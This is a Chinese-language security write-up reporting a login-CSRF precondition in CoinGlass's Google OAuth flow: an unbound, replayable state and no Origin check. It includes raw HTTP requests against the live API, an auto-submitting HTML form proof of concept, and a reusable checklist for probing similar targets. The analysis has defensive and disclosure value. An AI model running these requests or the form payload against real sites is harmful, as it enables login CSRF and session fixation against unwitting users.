# CoinGlass Google 登录：state 不绑定调用方、可重放、换票不校验 Origin（登录 CSRF 前置）

## 一、结论

`POST https://fapi.coinglass.com/coin-community/api/user/v2/google/auth` 的 `state`：

- 由匿名接口 `POST /coin-community/api/user/oauth/nonce` 签发，响应**不下发 Set-Cookie**，state 不写入任何服务端会话；
- 服务端只校验 state 的**存在性与格式**，不校验它与 UA / Cookie(obe,at,rt) / Origin / IP / params / from 的任何绑定；
- 校验失败（凭 code 换票失败）后 state **不被消费**，可无限重放；
- 换票接口**不校验 Origin**，属跨站可发的简单 POST（form-urlencoded，无预检）。

前端 only 的防线：`pages/google_auth/callback` chunk 里的 `vm()` 只比对 `sessionStorage['google-oauth-pending']`（state 相同且 `createdAt < 600000ms`），改不了服务端事实。

=> 具备**登录 CSRF / 会话固定**的前置条件：受害者一旦被引导提交攻击者的 (code, state) 对，其浏览器就可能被写入**攻击者账号**的 `at` / `rt`（Domain=coinglass.com）。
=> 局限：完成最后一步需要攻击者自持 Google 账号并在 `redirect_uri=https://www.coinglass.com/google_auth/callback` 上截获一次有效 authorization code；本环境不具备，未真实观察到 at/rt 下发，故只主张「已实测的前置缺陷」。

## 二、请求（零账号、零 Cookie）

### 0. 匿名签发 state

```
POST /coin-community/api/user/oauth/nonce HTTP/2
Host: fapi.coinglass.com
Content-Type: application/x-www-form-urlencoded

provider=google
```

响应：

```json
{"code":"0","success":true,"data":{
  "clientId":"640196297908-aflop89vr1qif04nmr5u1qkd2kf9i82a.apps.googleusercontent.com",
  "state":"ITxPImPHFkevJ6qpjUSkjPArXGl04DqXcAV1_SsJ3ec",
  "nonce":"..."}}
```

关键点：**无 Set-Cookie**。state 是纯字符串，随便谁拿到都能拿去用。

### 1. 异 UA / 异 Cookie / 异 Origin 复用（换票环节）

```
POST /coin-community/api/user/v2/google/auth HTTP/2
Host: fapi.coinglass.com
Content-Type: application/x-www-form-urlencoded
Origin: https://evil.example
User-Agent: python-requests/2.31.0
Cookie: at=z_fake; rt=l_fake; obe=w_fake

code=AAAA&state=<上一步的 state>&params=language@en&from=web
```

响应：

```json
{"code":"40001","msg":"Google authorization failed. Please reauthorize.","success":false}
```

判读：state **通过了**校验，只是 code 换票失败。若 state 不通过，文案会是 `Please restart authorization`。

### 2. 换出口 IP + 同一 state 二次提交

同一 state 从另一个出口 IP（37.4.251.60）再发一次，`code=IIII`：

```json
{"code":"40001","msg":"Google authorization failed. Please reauthorize.","success":false}
```

判读：未绑定 IP，且未被消费（可重放）。

### 3. 阴性对照（必须做）

| 变体 | 响应 |
|---|---|
| 截断 / 垃圾 state | `{"code":"40001","msg":"Please restart authorization"}` |
| 不传 state | `Required String parameter 'state' is not present` |
| 合法 state + 垃圾 code | `{"code":"40001","msg":"Google authorization failed. Please reauthorize."}` |

只有第三种是「state 有效」，前两种说明服务端确实在校验 state —— 这正是把「不校验 state」与「校验了但不绑定」区分开的依据。

## 三、利用链（未完成，需自持 Google 账号）

1. 攻击者用自有 Google 账号走一次 OAuth，`redirect_uri=https://www.coinglass.com/google_auth/callback`，从回调里截获一次性 `code`（自控浏览器/代理即可）。
2. 匿名 `POST /coin-community/api/user/oauth/nonce` 取一个新的、未消费的 `state`。
3. 投放给受害者（钓鱼页 / 任意可发 HTML 的位置）自动提交：

```html
<form id=f method=POST
      action="https://fapi.coinglass.com/coin-community/api/user/v2/google/auth"
      enctype="application/x-www-form-urlencoded">
  <input name=code  value="<ATTACKER_CODE>">
  <input name=state value="<FRESH_STATE>">
  <input name=params value="language@en">
  <input name=from  value="web">
</form>
<script>f.submit()</script>
```

4. 观察响应是否对 `www.coinglass.com` 下发 `at` / `rt` Cookie。若下发，受害者后续所有操作都在攻击者账号下（登录 CSRF / 会话固定），攻击者可读其私有数据、或在其名下留下痕迹。

## 四、判据清单（换同类目标时直接套）

1. nonce 签发响应有无 Set-Cookie → 无则 state 大概率不绑会话。
2. 换 UA/Cookie/Origin/IP/params/from 后，错误文案仍是「换票失败」而非「重启授权」→ 不绑定。
3. 同一 state 连发 2~3 次仍「换票失败」→ 不消费。
4. 换票端点是否接受 `Origin: https://evil.example` 的 form POST 且无 CORS 预检 → 可跨站。
5. 前端防线是否只在 sessionStorage/localStorage → 对攻击者无效。

## 五、常见误判

- **自己的 state 也回 "Please restart authorization"**：state 已过期/被消费，重新取 nonce 再试；别据此认为校验严格。
- **返回 HTML / 403 / body 被截断**：命中本机代理页，加 `curl --noproxy '*'`。
- **200 但 body 仅 42 字节 `{"code":500}`**：路径或前缀错误，fapi 非 `/coin-community/...` 路径一律给这个。
- **注意区分产品**：CoinGlass 与 CoinGecko 是两家，OAuth 栈不同（后者是 Rails + OmniAuth），判据不可直接互套。